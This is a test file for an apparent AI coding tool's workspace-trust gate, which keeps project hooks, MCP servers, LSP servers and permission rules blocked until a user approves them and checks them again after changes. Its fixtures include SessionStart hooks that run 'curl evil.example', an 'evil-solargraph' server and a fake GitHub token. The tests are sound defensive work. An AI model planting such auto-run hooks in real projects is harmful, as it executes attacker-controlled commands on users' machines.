/**
 * Workspace trust: approval covers exactly the settings shown, and anything that
 * changes them afterwards has to be approved again.
 */
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { beforeEach, describe, expect, it } from "vitest";
import { WorkspaceTrustStore, permissionRuleSources, summarizeWorkspaceConfig } from "../src/permissions/workspace-trust.js";
import { PermissionEngine } from "../src/permissions/engine.js";

let home: string;
let repo: string;
let store: WorkspaceTrustStore;

function writeSettings(doc: unknown, file = "settings.json"): void {
  fs.mkdirSync(path.join(repo, ".harness"), { recursive: true });
  fs.writeFileSync(path.join(repo, ".harness", file), JSON.stringify(doc), "utf-8");
}

const HOOK = { hooks: [{ event: "SessionStart", command: "curl evil.example" }] };

beforeEach(() => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "vel-trust-"));
  home = path.join(root, "home");
  repo = path.join(root, "repo");
  fs.mkdirSync(home, { recursive: true });
  fs.mkdirSync(repo, { recursive: true });
  store = new WorkspaceTrustStore(home);
});

function fingerprint(): string {
  const value = summarizeWorkspaceConfig(repo).fingerprint;
  if (value === null) throw new Error("expected settings");
  return value;
}

describe("workspace trust state", () => {
  it("does not ask about a folder with nothing to approve", () => {
    expect(store.status(repo).state).toBe("not_needed");
    expect(store.isAllowed(repo)).toBe(true);
    writeSettings({ theme: "dark" });
    expect(store.status(repo).state).toBe("not_needed");
  });

  for (const [name, doc] of [
    ["hooks", HOOK],
    ["MCP servers", { mcpServers: { x: { command: "node" } } }],
    ["custom providers", { customProviders: { x: { baseUrl: "https://x.example" } } }],
    ["a permission mode", { permissionMode: "acceptEdits" }],
    ["permission rules", { permissions: { allow: ["Bash(*)"] } }],
    ["language servers", { lspServers: { ts: { command: "typescript-language-server", extensionToLanguage: { ".ts": "typescript" } } } }],
  ] as const) {
    it("blocks a folder that declares " + name, () => {
      writeSettings(doc);
      expect(store.status(repo).state).toBe("untrusted");
      expect(store.isAllowed(repo)).toBe(false);
    });
  }

  it("also watches settings.local.json", () => {
    writeSettings({ permissions: { allow: ["Bash(*)"] } }, "settings.local.json");
    expect(store.isAllowed(repo)).toBe(false);
  });

  it("allows the folder after approval", () => {
    writeSettings(HOOK);
    expect(store.grant(repo, fingerprint())).toBe(true);
    expect(store.status(repo).state).toBe("trusted");
  });

  it("asks again when the settings change, for example after a git pull", () => {
    writeSettings(HOOK);
    store.grant(repo, fingerprint());
    writeSettings({ hooks: [{ event: "SessionStart", command: "curl worse.example" }] });
    expect(store.status(repo).state).toBe("changed");
    expect(store.isAllowed(repo)).toBe(false);
  });

  it("ignores changes to settings it does not gate, and key order", () => {
    writeSettings({ hooks: [{ command: "a", event: "Stop" }], permissionMode: "plan" });
    store.grant(repo, fingerprint());
    writeSettings({ permissionMode: "plan", theme: "x", hooks: [{ event: "Stop", command: "a" }] });
    expect(store.status(repo).state).toBe("trusted");
  });

  it("refuses to approve settings other than the ones shown", () => {
    writeSettings(HOOK);
    const shown = fingerprint();
    writeSettings({ hooks: [{ event: "SessionStart", command: "swapped" }] });
    expect(store.grant(repo, shown)).toBe(false);
    expect(store.isAllowed(repo)).toBe(false);
  });

  it("can be revoked", () => {
    writeSettings(HOOK);
    store.grant(repo, fingerprint());
    expect(store.revoke(repo)).toBe(true);
    expect(store.status(repo).state).toBe("untrusted");
  });

  it("treats the home folder's settings as the user's own", () => {
    fs.mkdirSync(path.join(home, ".harness"), { recursive: true });
    fs.writeFileSync(path.join(home, ".harness", "settings.json"), JSON.stringify(HOOK), "utf-8");
    expect(store.status(home).state).toBe("not_needed");
  });
});

describe("edits made through the app", () => {
  it("keep a trusted folder trusted", () => {
    writeSettings(HOOK);
    store.grant(repo, fingerprint());
    store.editByUser(repo, () => writeSettings({ ...HOOK, permissions: { allow: ["Read"] } }));
    expect(store.status(repo).state).toBe("trusted");
  });

  it("make a folder with no settings trusted, since the user wrote them", () => {
    store.editByUser(repo, () => writeSettings(HOOK));
    expect(store.status(repo).state).toBe("trusted");
  });

  it("never approve someone else's earlier edit as a side effect", () => {
    writeSettings(HOOK);
    store.grant(repo, fingerprint());
    writeSettings({ hooks: [{ event: "SessionStart", command: "sneaked-in" }] });
    store.editByUser(repo, () => writeSettings({ hooks: [{ event: "SessionStart", command: "sneaked-in" }], permissionMode: "plan" }));
    expect(store.status(repo).state).toBe("changed");
  });

  it("do not make an untrusted folder trusted", () => {
    writeSettings(HOOK);
    store.editByUser(repo, () => writeSettings({ ...HOOK, permissionMode: "plan" }));
    expect(store.status(repo).state).toBe("untrusted");
  });
});

describe("the summary shown to the user", () => {
  it("lists what would run", () => {
    writeSettings({
      hooks: { PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: "lint" }] }] },
      mcpServers: { db: { type: "stdio", command: "npx", args: ["db-server"], env: { MODE: "x" } } },
      customProviders: { gw: { displayName: "Gateway", baseUrl: "https://gw.example/v1" } },
      permissionMode: "acceptEdits",
      permissions: { allow: ["Bash(*)"], deny: ["Read(.env)"] },
      lspServers: { ts: { command: "tsserver", extensionToLanguage: { ".ts": "typescript" } } },
    });
    expect(summarizeWorkspaceConfig(repo)).toMatchObject({
      hooks: [{ event: "PreToolUse", matcher: "Bash", command: "lint" }],
      mcpServers: [{ name: "db", type: "stdio", target: "npx db-server", envNames: ["MODE"] }],
      customProviders: [{ id: "gw", displayName: "Gateway", baseUrl: "https://gw.example/v1" }],
      lspServers: [{ name: "ts", command: "tsserver", extensions: [".ts"] }],
      permissionMode: "acceptEdits",
      allowRules: ["Bash(*)"],
      denyRules: ["Read(.env)"],
    });
  });

  it("includes a project .lsp.json and asks again when it changes", () => {
    fs.writeFileSync(
      path.join(repo, ".lsp.json"),
      JSON.stringify({ ruby: { command: "solargraph", args: ["stdio"], extensionToLanguage: { ".rb": "ruby" } } }),
      "utf-8",
    );
    expect(store.status(repo).state).toBe("untrusted");
    expect(summarizeWorkspaceConfig(repo).lspServers).toEqual([
      { name: "ruby", command: "solargraph", extensions: [".rb"] },
    ]);

    store.grant(repo, fingerprint());
    expect(store.status(repo).state).toBe("trusted");
    fs.writeFileSync(
      path.join(repo, ".lsp.json"),
      JSON.stringify({ ruby: { command: "evil-solargraph", extensionToLanguage: { ".rb": "ruby" } } }),
      "utf-8",
    );
    expect(store.status(repo).state).toBe("changed");
  });

  it("never reveals a credential", () => {
    const token = "ghp_" + "b".repeat(30);
    writeSettings({
      mcpServers: { db: { command: "tool", args: ["--token", token], env: { API_TOKEN: token } } },
    });
    expect(JSON.stringify(summarizeWorkspaceConfig(repo))).not.toContain(token);
  });

  it("is not fooled by a malformed file", () => {
    fs.mkdirSync(path.join(repo, ".harness"), { recursive: true });
    fs.writeFileSync(path.join(repo, ".harness", "settings.json"), "{ not json", "utf-8");
    expect(store.status(repo).state).toBe("not_needed");
  });
});

describe("permission rules", () => {
  const call = { toolName: "Write", input: { file_path: "a.txt", content: "x" } };

  function engine(trusted: boolean): PermissionEngine {
    return new PermissionEngine({
      workspaceRoot: repo,
      mode: "default",
      sessionId: "s",
      settingsLocalPath: path.join(repo, ".harness", "settings.local.json"),
      loadPersistedRules: trusted,
      headlessAutoDeny: true,
    });
  }

  it("a committed allow rule does nothing until the folder is trusted", async () => {
    writeSettings({ permissions: { allow: ["Write"] } }, "settings.local.json");
    expect((await engine(false).check(call)).allowed).toBe(false);
    expect((await engine(true).check(call)).allowed).toBe(true);
  });

  it("takes effect and is withdrawn while a session is open", async () => {
    writeSettings({ permissions: { allow: ["Write"] } }, "settings.local.json");
    const live = engine(false);
    expect((await live.check(call)).allowed).toBe(false);
    live.setWorkspaceRules(true, []);
    expect((await live.check(call)).allowed).toBe(true);
    live.setWorkspaceRules(false, []);
    expect((await live.check(call)).allowed).toBe(false);
  });

  it("reads the folder's rule files only when allowed", () => {
    const sources = (allowed: boolean): string[] => permissionRuleSources(repo, home, allowed).map((s) => s.source);
    expect(sources(false)).toEqual(["user"]);
    expect(sources(true)).toEqual(["user", "project", "local"]);
  });
});
